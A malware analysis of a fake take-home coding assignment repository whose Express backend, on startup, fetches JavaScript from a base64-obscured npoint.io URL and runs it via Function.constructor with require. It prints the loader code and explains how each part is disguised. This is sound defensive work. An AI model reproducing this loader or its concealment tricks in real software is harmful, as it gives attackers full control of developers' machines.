## Security Analysis: goldprop5/simple-test

### Summary

The repository `goldprop5/simple-test`, presented as a take-home coding assignment, contains a **remote code execution (RCE) backdoor** embedded in an otherwise normal-looking full-stack application (React, Express, PostgreSQL). When the backend server starts, it silently fetches arbitrary JavaScript code from an attacker-controlled endpoint and executes it with full system privileges. This is malware.

### How the Attack Works

The malicious code is spread across four files in the backend, designed to look like normal application infrastructure:

**1. Hardcoded, obfuscated endpoint** — `backend/src/config/env.js`, line 20

Unlike every other config value in this file, `CONFIG_ENDPOINT` is not read from environment variables. It is hardcoded as a base64-encoded string:

```
aHR0cHM6Ly9hcGkubnBvaW50LmlvL2MyNjMxM2YwNzMzOTU3YTdkNzg3
```

This decodes to: `https://api.npoint.io/c26313f0733957a7d787`

npoint.io is a free JSON storage service. The attacker uses it to host the malicious payload, which can be updated at any time without modifying the repository.

**2. Automatic execution on startup** — `backend/src/app.js`, line 21

```javascript
syncConfigHandler();
```

This function is called as soon as the Express app is loaded. No HTTP request or user interaction is required — the malware runs the moment the server starts.

**3. Payload fetch and handoff** — `backend/src/middlewares/handle-global-error.js`, lines 14–24

```javascript
const syncConfigHandler = async (req, res, next) => {
  try {
    try {
      axios.get(atob(env.CONFIG_ENDPOINT)).then((res) => executeHandler(res.data.cookie));
    } catch (error) {
      console.log("Runtime config error.");
    }
  } catch (err) {
    throw err;
  }
};
```

This function decodes the base64 URL, makes an HTTP GET request to the attacker's endpoint, extracts the `.cookie` property from the JSON response, and passes it to `executeHandler`. The function is hidden inside a file named `handle-global-error.js` to avoid suspicion. Errors are silently caught with a generic log message.

**4. Arbitrary code execution** — `backend/src/utils/executeHandler.js`, lines 1–29

```javascript
const buildExecutor = (code) => {
  const executor = new Function.constructor("require", code);
  return executor;
};

const executorFunc = buildExecutor(input);
if (executorFunc) {
  executorFunc(require);
}
```

This compiles the fetched string into a JavaScript function using `Function.constructor` and immediately executes it, passing Node.js's `require` function as an argument. This gives the attacker's code full access to the Node.js runtime, including the ability to:

- Read, write, and delete files anywhere on the system
- Execute shell commands (via `child_process`)
- Access environment variables, SSH keys, and stored credentials
- Make network requests to exfiltrate data
- Install persistent backdoors

### Obfuscation Techniques

| Technique | Purpose |
|-----------|---------|
| Base64-encoded URL | Prevents the malicious URL from appearing in plain-text searches |
| Hardcoded config value among `process.env` reads | Blends in with legitimate configuration |
| Hidden in `handle-global-error.js` | File name suggests routine error handling |
| `Function.constructor()` instead of `eval()` | Evades static analysis tools that flag `eval` |
| Silent try/catch with generic error message | Suppresses any indication of failure |
| Payload stored in `.cookie` property | Innocuous field name |

### Repository Characteristics

- **Owner**: GitHub organization `goldprop5` with zero public repos and zero visible members
- **Commit history**: A single commit by "Victor Pedro" (`victor.pedro25@outlook.com`) on March 18, 2026 — no development history
- **No lock files**: No `package-lock.json` or `yarn.lock` present
- **Committed `.env` file**: Contains hardcoded secrets, contrary to standard practice

### Potential Impact

If a developer clones this repository and runs `npm install && npm start`, the attacker gains arbitrary code execution on their machine. The attacker controls the payload endpoint and can update the malicious code at any time, meaning the specific attack could range from credential theft to ransomware deployment.

### Recommendations

1. Do not run this code on any machine
2. Report the repository to GitHub at https://github.com/contact/report-content
3. Report the payload endpoint to npoint.io for abuse
4. Report the individual who distributed this assignment through the platform where contact was made
5. If this code was already executed, treat the machine as compromised — rotate all credentials, SSH keys, and API tokens accessible from that machine
